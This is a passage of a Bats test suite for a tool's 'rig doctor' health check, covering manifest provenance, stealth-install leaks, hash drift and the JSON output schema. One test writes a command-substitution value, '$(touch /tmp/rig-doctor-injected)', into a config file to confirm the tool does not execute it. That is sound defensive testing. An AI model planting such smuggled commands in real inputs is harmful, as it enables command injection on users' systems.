  git -C "$CASE_DIR" commit -qm 'chore(release): v9.9.9'

  run env PATH="$FAKE_BIN:$PATH" \
    FAKE_PR_PAYLOAD='[{"title":"chore(release): v9.9.9","body":"# no-issue"}]' \
    "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["recent_commit_references"]["state"]=="fail", c["recent_commit_references"]; assert "chore(release): v9.9.9" in c["recent_commit_references"]["detail"], c["recent_commit_references"]; assert c["recent_pr_references"]["state"]=="pass", c["recent_pr_references"]'
}

@test "doctor fails an ordinary unlinked PR but passes a bypassed release PR (#931)" {
  init_github_case
  git -C "$CASE_DIR" commit -qm 'chore(release): v9.9.9' -m '# no-issue'

  run env PATH="$FAKE_BIN:$PATH" \
    FAKE_PR_PAYLOAD='[{"title":"feat: unlinked pull request","body":"No issue reference here."}]' \
    "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["recent_commit_references"]["state"]=="pass", c["recent_commit_references"]; assert c["recent_pr_references"]["state"]=="fail", c["recent_pr_references"]; assert "first drift: feat: unlinked pull request" in c["recent_pr_references"]["detail"], c["recent_pr_references"]'
}

@test "doctor names a missing gh as required only for the github tracker (#907)" {
  printf 'issue-tracking: github\n' > "$CASE_DIR/CLAUDE.md"
  # Force the shared missing-command hook instead of trimming PATH: ubuntu
  # runners ship /usr/bin/gh, so a PATH-only shim would not be hermetic.
  run env _RIG_TEST_MISSING_COMMANDS=gh "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["github_auth"]["state"]=="fail", c["github_auth"]; assert "gh is missing" in c["github_auth"]["detail"], c["github_auth"]; assert "required only when issue-tracking is github" in c["github_auth"]["detail"], c["github_auth"]'
}

@test "doctor skips github_auth for a non-GitHub tracker (#907)" {
  printf 'issue-tracking: none\n' > "$CASE_DIR/CLAUDE.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["github_auth"]["state"]=="skipped", c["github_auth"]; assert "not required for none" in c["github_auth"]["detail"], c["github_auth"]'
}

write_fixture_provenance_validator() {
  # Minimal stand-in for the real installer/validate-manifest-provenance.py
  # (444-B / #448): same CLI contract (positional metadata path arg), same
  # JSON shape and exit codes (0 ok, 1 malformed found, 2 unreadable/bad
  # schema). Doctor only depends on that contract, not the real script's
  # internals, so this fixture lets 444-H's gate be tested independently of
  # #448 landing.
  mkdir -p "$1"
  cat > "$1/validate-manifest-provenance.py" <<'PYEOF'
#!/usr/bin/env python3
import json, sys
try:
    with open(sys.argv[1], encoding="utf-8") as fh:
        data = json.load(fh)
except (OSError, ValueError) as exc:
    print(json.dumps({"ok": False, "error": {"code": "manifest-unreadable", "message": str(exc)}}))
    sys.exit(2)
entries = data.get("entries", {})
malformed, legacy = [], []
known_providers = {"claude", "codex", "opencode", "both", "all", "none", "claude,opencode", "codex,opencode"}
for rel, entry in sorted(entries.items()):
    provider = entry.get("provider")
    if provider is not None and provider not in known_providers:
        malformed.append({"path": rel, "problems": [{"field": "provider", "reason": f"unrecognized value: {provider!r}"}]})
    elif all(entry.get(f) is None for f in ("base_revision", "generator", "provider")):
        legacy.append(rel)
ok = not malformed
print(json.dumps({"ok": ok, "checked": len(entries), "malformed": malformed, "legacy_provenance": legacy}))
sys.exit(0 if ok else 1)
PYEOF
}

write_fixture_stealth_auditor() {
  # Minimal stand-in for the real installer/audit-stealth.py (444-D / #449):
  # same CLI contract (positional target path arg), same JSON shape and exit
  # codes (0 ok/no-leak, 1 leak found, 2 not-a-git-repo). Doctor only depends
  # on that contract.
  mkdir -p "$1"
  cat > "$1/audit-stealth.py" <<'PYEOF'
#!/usr/bin/env python3
import json, os, sys
target = os.path.abspath(sys.argv[1])
if not os.path.isdir(os.path.join(target, ".git")):
    print(json.dumps({"ok": False, "error": {"code": "not-a-git-repo", "message": "not a git repo"}}))
    sys.exit(2)
if not os.path.exists(os.path.join(target, ".rigpath")):
    print(json.dumps({"ok": True, "target": target, "stealth": False, "message": "not a stealth install", "artifacts": []}))
    sys.exit(0)
leak_path = os.path.join(target, "bin", "rig-sprint")
leaks = []
if os.path.exists(leak_path):
    leaks.append({"path": "bin/rig-sprint", "status": "untracked_leak"})
print(json.dumps({"ok": not leaks, "target": target, "stealth": True, "artifacts": leaks, "leak_count": len(leaks)}))
sys.exit(0 if not leaks else 1)
PYEOF
}

@test "downstream doctor omits release-engineering gates whose tools never ship" {
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert "manifest_provenance" not in c and "stealth_status" not in c and "idempotence" not in c
assert not any("#448" in x["detail"] or "#449" in x["detail"] or "test_install_idempotence" in x["detail"] for x in d["checks"])
assert c["manifest_mode_hash"]["ok"] and "no manifest metadata file" in c["manifest_mode_hash"]["detail"]
assert c["stale_manifest_entries"]["state"] == "pass" and c["stale_manifest_entries"]["detail"] == "no stale entries"'
}

@test "doctor inside a Rig source checkout reports the idempotence test pointer" {
  mkdir -p "$CASE_DIR/tests"
  : > "$CASE_DIR/install.sh"
  : > "$CASE_DIR/tests/test_install_idempotence.bats"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["idempotence"]["state"] == "skipped" and "test_install_idempotence.bats" in c["idempotence"]["detail"]'
}

@test "manifest provenance gate reports a malformed entry once the validator is present" {
  write_fixture_provenance_validator "$BATS_TEST_TMPDIR/installer-fixture"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "CLAUDE.md": {"sha256": "x", "owner": "user", "provider": "not-a-real-provider"},
    ".claude/commands/rig-task.md": {"sha256": "x", "owner": "rig", "base_revision": "1.0.0", "generator": "install.sh", "provider": "claude"}
  }
}
EOF
  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_provenance"); assert not c["ok"] and "CLAUDE.md" in c["detail"] and "provider" in c["detail"]'
}

@test "manifest provenance gate accepts legacy entries without failing" {
  write_fixture_provenance_validator "$BATS_TEST_TMPDIR/installer-fixture"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "CLAUDE.md": {"sha256": "x", "owner": "user"},
    ".claude/commands/rig-task.md": {"sha256": "45a050504d3a25441a1882ab4ffdfd0de8c4c6e91ef82910f29986acbb8cf423", "owner": "rig", "mode": "644"}
  }
}
EOF
  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_provenance"); assert c["ok"] and "legacy" in c["detail"]'
}

@test "manifest provenance gate detects a future base_revision using the real validator (issue #463)" {
  # Exercises the actual installer/validate-manifest-provenance.py (not the
  # fixture stand-in above) wired through doctor's --running-version arg, so
  # this covers a real consuming path end to end, not the validator alone.
  printf '1.0.0\n' > "$CASE_DIR/.rig/VERSION"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "CLAUDE.md": {"sha256": "x", "owner": "user", "base_revision": "99.0.0", "generator": "install.sh", "provider": "claude"},
    ".claude/commands/rig-task.md": {"sha256": "x", "owner": "user", "base_revision": "1.0.0", "generator": "install.sh", "provider": "claude"}
  }
}
EOF
  run env _RIG_INSTALLER_DIR="$BATS_TEST_DIRNAME/../installer" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_provenance"); assert not c["ok"] and "future base_revision" in c["detail"] and "CLAUDE.md" in c["detail"] and "99.0.0" in c["detail"]'
}

@test "manifest provenance gate is unaffected by base_revision equal to or older than the installed VERSION (issue #463)" {
  printf '1.0.0\n' > "$CASE_DIR/.rig/VERSION"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "CLAUDE.md": {"sha256": "x", "owner": "user", "base_revision": "1.0.0", "generator": "install.sh", "provider": "claude"},
    ".claude/commands/rig-task.md": {"sha256": "45a050504d3a25441a1882ab4ffdfd0de8c4c6e91ef82910f29986acbb8cf423", "owner": "rig", "mode": "644", "base_revision": "0.9.0", "generator": "install.sh", "provider": "claude"}
  }
}
EOF
  run env _RIG_INSTALLER_DIR="$BATS_TEST_DIRNAME/../installer" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_provenance"); assert c["ok"]'
}

@test "stealth-status gate reports an untracked launcher leak once the auditor is present" {
  write_fixture_stealth_auditor "$BATS_TEST_TMPDIR/installer-fixture"
  local external="$BATS_TEST_TMPDIR/external-rig"
  mkdir -p "$external/memory"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.rigpath\nbin/rig\n' > "$CASE_DIR/.git/info/exclude"
  printf '#!/usr/bin/env bash\n' > "$CASE_DIR/bin/rig-sprint"
  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="stealth_status"); assert not c["ok"] and "bin/rig-sprint" in c["detail"]'
}

@test "stealth-status gate passes clean when the auditor is present and finds no leaks" {
  write_fixture_stealth_auditor "$BATS_TEST_TMPDIR/installer-fixture"
  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="stealth_status"); assert c["ok"] and "not a stealth install" in c["detail"]'
}

@test "manifest mode/hash drift is detected for rig-owned entries only" {
  printf 'edited\n' > "$CASE_DIR/.claude/commands/rig-ship.md"
  local good_hash; good_hash="$(python3 -c "import hashlib; print(hashlib.sha256(open('$CASE_DIR/.claude/commands/rig-task.md','rb').read()).hexdigest())")"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<EOF
{
  "schema_version": 1,
  "entries": {
    ".claude/commands/rig-task.md": {"sha256": "$good_hash", "owner": "rig", "mode": "644"},
    ".claude/commands/rig-ship.md": {"sha256": "0000000000000000000000000000000000000000000000000000000000000000", "owner": "rig", "mode": "644"},
    "CLAUDE.md": {"sha256": "irrelevant-because-user-owned", "owner": "user", "mode": "644"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_mode_hash"); assert not c["ok"] and "rig-ship.md" in c["detail"] and "hash mismatch" in c["detail"] and "CLAUDE.md" not in c["detail"]'
}

@test "manifest mode/hash gate fails instead of vacuously passing when entries exist but none are Rig-owned (retro-audit finding, PR #450)" {
  # An installed Rig project always has dozens of Rig-owned manifest
  # entries. A manifest with SOME entries but zero owner:rig ones is
  # suspicious -- e.g. an upgrade that only ever needed to record
  # user-owned hashes, never touching a single Rig-owned file that
  # session. Silently passing here would be the same "no evidence
  # recorded, so assume safe" anti-pattern already fixed elsewhere
  # (issue #470/#471) — this must fail, not pass vacuously.
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<EOF
{
  "schema_version": 1,
  "entries": {
    "CLAUDE.md": {"sha256": "irrelevant-because-user-owned", "owner": "user", "mode": "644"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="manifest_mode_hash"); assert not c["ok"] and "none are Rig-owned" in c["detail"]'
}

@test "stale manifest entries are reported for artifacts missing from disk" {
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "bin/rig-vanished": {"sha256": "x", "owner": "rig", "mode": "755"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="stale_manifest_entries"); assert not c["ok"] and "bin/rig-vanished" in c["detail"]'
}

@test "flat-only stale aliases are reported stale and use the same projection in command and skill checks" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  printf 'hash .claude/commands/retired-alias.md\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  printf 'hash .agents/skills/retired-alias/references/command.md\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  python3 - "$CASE_DIR" <<'PY'
import hashlib, json, pathlib, sys
project = pathlib.Path(sys.argv[1])
entries = {}
for rel in (".claude/commands/rig-task.md", ".claude/commands/rig-ship.md"):
    path = project / rel
    entries[rel] = {
        "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
        "owner": "rig",
        "mode": None,
    }
(project / ".rig/memory/.rig-manifest.json").write_text(
    json.dumps({"schema_version": 1, "entries": entries}))
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "fail" and "retired-alias.md" in c["stale_manifest_entries"]["detail"] and "retired-alias/references/command.md" in c["stale_manifest_entries"]["detail"], c["stale_manifest_entries"]
assert c["claude_commands"]["state"] == "fail" and "retired-alias.md" in c["claude_commands"]["detail"], c["claude_commands"]
assert c["codex_skill_parity"]["state"] == "fail" and "retired-alias" in c["codex_skill_parity"]["detail"], c["codex_skill_parity"]'

  # Simulate --repair-stale dropping the missing flat-only rows from both
  # halves; doctor must agree across all three checks.
  python3 - "$CASE_DIR" <<'PY'
import pathlib, sys
project = pathlib.Path(sys.argv[1])
flat = project / ".rig/memory/.rig-manifest"
keep = [
    line for line in flat.read_text().splitlines()
    if line.split(None, 1)[-1:] not in (
        [".claude/commands/retired-alias.md"],
        [".agents/skills/retired-alias/references/command.md"],
    )
]
flat.write_text("\n".join(keep) + "\n")
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "pass" and c["stale_manifest_entries"]["detail"] == "no stale entries", c["stale_manifest_entries"]
assert c["claude_commands"]["state"] == "pass", c["claude_commands"]
assert c["codex_skill_parity"]["state"] == "pass", c["codex_skill_parity"]'
}

@test "legacy flat-only manifests audit stale entries safely and keep wrong-type and symlink findings non-destructive" {
  local flat="$CASE_DIR/.rig/memory/.rig-manifest"
  local metadata="$CASE_DIR/.rig/memory/.rig-manifest.json"
  local saved="$BATS_TEST_TMPDIR/manifest.before"
  [ ! -e "$metadata" ]
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "pass" and "no stale entries" in c["stale_manifest_entries"]["detail"]'

  cp "$flat" "$saved"
  printf 'hash .claude/commands/legacy-flat-missing.md\n' >> "$flat"
  printf 'hash ../outside.md\nhash /absolute/outside.md\n' >> "$flat"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "fail" and "legacy-flat-missing.md" in c["stale_manifest_entries"]["detail"], c["stale_manifest_entries"]
assert "../outside.md" not in c["stale_manifest_entries"]["detail"] and "/absolute/outside.md" not in c["stale_manifest_entries"]["detail"], c["stale_manifest_entries"]
assert c["claude_commands"]["state"] == "fail" and "legacy-flat-missing.md" in c["claude_commands"]["detail"], c["claude_commands"]'
  [ ! -e "$metadata" ]

  cp "$saved" "$flat"
  cp "$CASE_DIR/.claude/commands/rig-ship.md" "$BATS_TEST_TMPDIR/rig-ship.before"
  rm "$CASE_DIR/.claude/commands/rig-ship.md"
  mkdir "$CASE_DIR/.claude/commands/rig-ship.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "pass" and c["stale_manifest_entries"]["detail"] == "no stale entries", c["stale_manifest_entries"]'
  [ -d "$CASE_DIR/.claude/commands/rig-ship.md" ]
  [ ! -e "$metadata" ]

  rmdir "$CASE_DIR/.claude/commands/rig-ship.md"
  ln -s /nonexistent-doctor-stale-target "$CASE_DIR/.claude/commands/rig-ship.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "pass" and c["stale_manifest_entries"]["detail"] == "no stale entries", c["stale_manifest_entries"]'
  [ -L "$CASE_DIR/.claude/commands/rig-ship.md" ]
  [ ! -e "$metadata" ]
  rm "$CASE_DIR/.claude/commands/rig-ship.md"
  cp "$BATS_TEST_TMPDIR/rig-ship.before" "$CASE_DIR/.claude/commands/rig-ship.md"
}

@test "carried rename paths require a non-empty target before leaving stale and expected sets" {
  printf 'hash .claude/commands/old-carried.md\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {},
  "carried_renames": {
    ".claude/commands/old-carried.md": {"to": ""}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "fail" and ".claude/commands/old-carried.md" in c["stale_manifest_entries"]["detail"], c["stale_manifest_entries"]
assert c["claude_commands"]["state"] == "fail" and "old-carried.md" in c["claude_commands"]["detail"], c["claude_commands"]'

  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {},
  "carried_renames": {
    ".claude/commands/old-carried.md": {"to": ".claude/commands/rig-task.md"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "pass" and c["stale_manifest_entries"]["detail"] == "no stale entries", c["stale_manifest_entries"]
assert c["claude_commands"]["state"] == "pass", c["claude_commands"]'
}

@test "manifest mode/hash and stale-entry gates resolve .rig/-prefixed entries against the external stealth dir, not project root" {
  local external="$BATS_TEST_TMPDIR/external-rig-manifest"
  mkdir -p "$external/memory" "$external/processes"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  printf 'workflow body\n' > "$external/processes/UPGRADE_WORKFLOW.md"
  local good_hash; good_hash="$(python3 -c "import hashlib; print(hashlib.sha256(open('$external/processes/UPGRADE_WORKFLOW.md','rb').read()).hexdigest())")"
  cat > "$external/memory/.rig-manifest.json" <<EOF
{
  "schema_version": 1,
  "entries": {
    ".rig/processes/UPGRADE_WORKFLOW.md": {"sha256": "$good_hash", "owner": "rig", "mode": "644"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["manifest_mode_hash"]["ok"] and "UPGRADE_WORKFLOW" not in c["manifest_mode_hash"]["detail"]; assert c["stale_manifest_entries"]["ok"] and "no stale entries" in c["stale_manifest_entries"]["detail"]'

  rm "$external/processes/UPGRADE_WORKFLOW.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert not c["manifest_mode_hash"]["ok"] and ".rig/processes/UPGRADE_WORKFLOW.md: missing" in c["manifest_mode_hash"]["detail"]; assert not c["stale_manifest_entries"]["ok"] and ".rig/processes/UPGRADE_WORKFLOW.md" in c["stale_manifest_entries"]["detail"]'
}

@test "template_placeholder_content gate flags an unfilled CLAUDE.md/PROJECT_BRIEF.md core section" {
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="template_placeholder_content"); assert c["ok"] and "no unfilled" in c["detail"]'

  printf '# proj\n\n## What this project is\n\n[One paragraph: what it does, who it'"'"'s for, and why it exists.]\n' > "$CASE_DIR/CLAUDE.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="template_placeholder_content"); assert not c["ok"] and "CLAUDE.md" in c["detail"] and "lessons-learned" in c["detail"]'
}

@test "doctor: upgrade_state_size passes below the documented threshold" {
  mkdir -p "$CASE_DIR/.rig/upgrade-reports" "$CASE_DIR/.rig/upgrade-conflicts" "$CASE_DIR/.rig-backup"
  python3 - "$CASE_DIR" <<'PY'
import os, sys
base = sys.argv[1]
for rel in (".rig/upgrade-reports/20261201_000000_1.json",
            ".rig/upgrade-conflicts/20261201_000000_1/CLAUDE.md.json",
            ".rig-backup/20261201_000000_1/file.md"):
    path = os.path.join(base, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as handle:
        handle.write(b"x" * 1024)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"])
item = next(x for x in d["checks"] if x["name"] == "upgrade_state_size")
assert item["state"] == "pass" and item["ok"] is True, item
assert "within the 10485760-byte (10 MiB) advisory threshold" in item["detail"], item
assert "fix" not in item, item
assert set(item) == {"name", "ok", "state", "detail"}, item
assert "upgrade-reports=1024 bytes" in item["detail"], item
assert "upgrade-conflicts=1024 bytes" in item["detail"], item
assert ".rig-backup=1024 bytes" in item["detail"], item'
}

@test "doctor: upgrade_state_size is advisory above the threshold and points at each prune verb" {
  mkdir -p "$CASE_DIR/.rig/upgrade-reports" "$CASE_DIR/.rig/upgrade-conflicts/20261201_000000_1" "$CASE_DIR/.rig-backup/20261201_000000_1"
  python3 - "$CASE_DIR" <<'PY'
import os, sys
base = sys.argv[1]
size = 10 * 1024 * 1024 + 1
for rel in (".rig/upgrade-reports/20261201_000000_1.json",
            ".rig/upgrade-conflicts/20261201_000000_1/CLAUDE.md.json",
            ".rig-backup/20261201_000000_1/file.md"):
    path = os.path.join(base, rel)
    with open(path, "wb") as handle:
        handle.truncate(size)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"])
item = next(x for x in d["checks"] if x["name"] == "upgrade_state_size")
assert item["state"] == "advisory" and item["ok"] is True, item
assert "over the 10485760-byte (10 MiB) advisory threshold" in item["detail"], item
for label in ("upgrade-reports", "upgrade-conflicts", ".rig-backup"):
    assert label in item["detail"], item
assert item["fix"] == ("upgrade-reports: rig upgrade reports prune; "
                       "upgrade-conflicts: rig upgrade conflicts prune; "
                       ".rig-backup: rig upgrade backups prune"), item["fix"]
assert set(item) <= {"name", "ok", "state", "detail", "fix"}, item'
}

@test "postflight gate JSON output stays schema-consistent across pass and fail states" {
  write_fixture_provenance_validator "$BATS_TEST_TMPDIR/installer-fixture"
  write_fixture_stealth_auditor "$BATS_TEST_TMPDIR/installer-fixture"
  export _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"])
names = {"manifest_provenance","stealth_status","manifest_mode_hash","stale_manifest_entries"}
present = {c["name"] for c in d["checks"]}
assert names <= present
for c in d["checks"]:
    base = {"name","ok","state","detail"}
    retention = {"source","retention_days"} if c["name"] == "transcript_retention" else set()
    assert base <= set(c) <= base | {"fix"} | retention
    assert c["state"] in ("pass","fail","skipped","advisory") and c["ok"] is (c["state"] != "fail")
    assert ("fix" in c) <= (c["state"] in ("fail", "advisory"))
    assert isinstance(c["ok"], bool) and isinstance(c["detail"], str)'

  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    "bin/rig-vanished": {"sha256": "x", "owner": "rig", "mode": "755"}
  }
}
EOF
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"])
for c in d["checks"]:
    base = {"name","ok","state","detail"}
    retention = {"source","retention_days"} if c["name"] == "transcript_retention" else set()
    assert base <= set(c) <= base | {"fix"} | retention
    assert c["state"] in ("pass","fail","skipped","advisory") and c["ok"] is (c["state"] != "fail")
    assert ("fix" in c) <= (c["state"] in ("fail", "advisory"))
    assert isinstance(c["ok"], bool) and isinstance(c["detail"], str)
assert d["ok"] is False'
}

@test "adversarial rigpath and unknown option fail closed without execution" {
  printf '%s\n' '$(touch /tmp/rig-doctor-injected)' > "$CASE_DIR/.rigpath"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  [ ! -e /tmp/rig-doctor-injected ]
  run "$CASE_DIR/bin/rig" doctor --repair --json
  [ "$status" -eq 64 ]
  json_assert 'import json,os; assert json.loads(os.environ["JSON_OUTPUT"])["error"] == "usage"'
}

@test "external install requires only the .rigpath exclusion (#665)" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  mkdir -p "$external/memory"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf '.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  run env HOME="$BATS_TEST_TMPDIR/home" "$CASE_DIR/bin/rig" doctor --json
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["stealth_exclusions"]["state"] == "pass" and c["stealth_exclusions"]["detail"] == "external: complete", c["stealth_exclusions"]'

  : > "$CASE_DIR/.git/info/exclude"
  run env HOME="$BATS_TEST_TMPDIR/home" "$CASE_DIR/bin/rig" doctor --json
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert not c["stealth_exclusions"]["ok"] and c["stealth_exclusions"]["detail"] == "external: missing: .rigpath"'
}

@test "a Rig directory under ~/.rig/projects is checked as stealth even with no exclusions (#665)" {
  local home="$BATS_TEST_TMPDIR/home" stealth
  stealth="$home/.rig/projects/proj"
  mkdir -p "$stealth/memory"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$stealth/memory/.rig-manifest"
  printf '%s\n' "$stealth" > "$CASE_DIR/.rigpath"
  : > "$CASE_DIR/.git/info/exclude"
  run env HOME="$home" "$CASE_DIR/bin/rig" doctor --json
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; x=c["stealth_exclusions"]; assert not x["ok"] and x["detail"].startswith("stealth: missing: CLAUDE.md, PROJECT_BRIEF.md, .claude, .rigpath"), x'
}

@test "stealth audit is not abandoned at the generic subprocess timeout" {
  # The audit walks every Rig artifact; on a large checkout it exceeds the 10s
  # default that quick git probes use. A 10s cap reported "audit failed to
  # execute" for a clean audit.
  local repo_root
  repo_root="$(cd "$BATS_TEST_DIRNAME/.." && pwd)"
  run grep -F 'stealth_run = run(stealth_command, timeout=120)' "$repo_root/templates/project/bin/rig"
  [ "$status" -eq 0 ]
